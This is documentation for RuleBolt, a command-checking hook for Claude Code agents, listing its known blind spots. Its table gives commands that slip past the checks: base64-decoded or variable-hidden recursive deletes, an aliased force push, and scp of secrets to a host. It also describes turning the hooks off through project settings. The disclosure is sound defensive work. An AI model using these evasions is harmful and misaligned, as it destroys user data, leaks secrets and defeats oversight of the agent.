# What RuleBolt does not do

RuleBolt catches the mistakes a well-meaning agent makes. It is not a sandbox, and it does not
hold back a program that wants to get around it. For that you need a container, a separate user
account or a virtual machine. RuleBolt works well inside one of those.

## Commands that get through

RuleBolt reads commands, it does not run them. What only becomes visible while running stays invisible.
Every line in this table is also a test, so the list stays true.

| Command | Why it gets through |
|---|---|
| `python3 cleanup.py` | The script is not read. |
| `echo 'rm -rf src' > x.sh; sh x.sh` | What a command writes into a file is not followed. |
| `a=rm; $a -rf src` | The program name is in a variable. |
| `echo cm0gLXJmIC8= \| base64 -d \| sh` | The text is decoded only when it runs. |
| `node -e "require('fs').rmSync('src',{recursive:true})"` | Program text inside other languages is only checked for a few patterns. |
| `git -c alias.x='push --force' x` | Git aliases are not resolved. |
| `scp -r secrets host:` | The folder name alone does not look like a secret file. |
| `rsync -a --delete a/ b/` | There is no rule for it yet. |

## A project can switch RuleBolt off

Claude Code reads settings from the project too. If a repository's `.claude/settings.json` contains
`"disableAllHooks": true`, or turns RuleBolt off under `enabledPlugins`, RuleBolt does not run there, and it cannot
warn you, because it never starts. We checked both with Claude Code 2.1.358.

Look at `.claude/settings.json` before you work in a repository you do not know. The agent itself may not add these
settings: `RB-SELF-001` stops that. In a team, hooks from centrally managed settings are not affected by a project's
`disableAllHooks`, according to the [hook documentation](https://code.claude.com/docs/en/hooks).

## Other limits

- **PowerShell** support covers the common cmdlets and aliases. Calls into .NET such as `[IO.Directory]::Delete()` are not recognized.
- **Windows** needs Git Bash, because the hook starts through `sh`. Without it the hook cannot start, and Claude Code blocks the calls it should have checked.
- **MCP tools** are not checked. RuleBolt looks at shell commands, file reads and searches, and file edits.
- **Without Python 3.9 or newer** nothing is checked. RuleBolt says so on every call.
- **When RuleBolt runs into an error itself,** it asks you. When it does not answer within 10 seconds or cannot start, Claude Code stops the call. That needs Claude Code 2.1.295 or newer. We have not tested older versions.
- **In unattended runs** (`claude -p`) nobody can answer a question, so Claude Code turns `ask` into a refusal.
